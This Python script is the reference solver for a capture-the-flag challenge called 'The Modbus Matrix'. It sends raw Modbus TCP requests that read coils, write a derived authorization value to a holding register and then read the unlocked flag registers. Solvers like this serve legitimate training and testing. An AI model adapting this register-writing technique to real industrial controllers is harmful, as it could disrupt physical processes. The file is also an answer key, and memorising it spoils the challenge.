#!/usr/bin/env python3
"""Reference solver for The Modbus Matrix challenge.

Usage: python solve.py [host] [port]
"""
import socket
import struct
import sys

FLAG_REGISTER_COUNT = 15  # 29-byte flag, padded to 30 bytes, 2 bytes per register


def modbus_request(s, trans_id, unit_id, fc, data):
    length = 2 + len(data)
    req = struct.pack(">HHHBB", trans_id, 0, length, unit_id, fc) + data
    s.sendall(req)
    return s.recv(1024)


def solve(host="127.0.0.1", port=502):
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((host, port))
    print(f"[*] Connected to {host}:{port}.")

    # 1. Read the coils (function code 1, address 0, quantity 8). This also
    #    starts the clock the server checks later.
    resp = modbus_request(s, 1, 1, 1, struct.pack(">HH", 0, 8))
    if len(resp) < 10 or resp[7] != 1:
        print("[-] Failed to read coils.")
        sys.exit(1)
    byte_val = resp[9]
    print(f"[+] Coil status byte: {byte_val}")

    # 2. Within the time window, write the derived value to the
    #    authorization register (function code 6, address 50).
    expected_val = (byte_val * 1337) % 65536
    print(f"[*] Writing authorization value {expected_val}...")
    resp = modbus_request(s, 2, 1, 6, struct.pack(">HH", 50, expected_val))
    if len(resp) < 10 or resp[7] != 6:
        print("[-] Failed to write the authorization register.")
        sys.exit(1)

    # 3. Read the now-unlocked flag registers (function code 3, address 100).
    resp = modbus_request(s, 3, 1, 3, struct.pack(">HH", 100, FLAG_REGISTER_COUNT))
    if len(resp) < 9 or resp[7] != 3:
        print("[-] Failed to read the flag registers.")
        sys.exit(1)

    byte_count = resp[8]
    flag_data = resp[9 : 9 + byte_count]
    flag = "".join(chr(b) for b in flag_data if b != 0)
    print(f"[+] Flag: {flag}")

    s.close()
    if "flag{" not in flag:
        sys.exit(1)
    return flag


if __name__ == "__main__":
    h = sys.argv[1] if len(sys.argv) > 1 else "127.0.0.1"
    p = int(sys.argv[2]) if len(sys.argv) > 2 else 502
    solve(h, p)
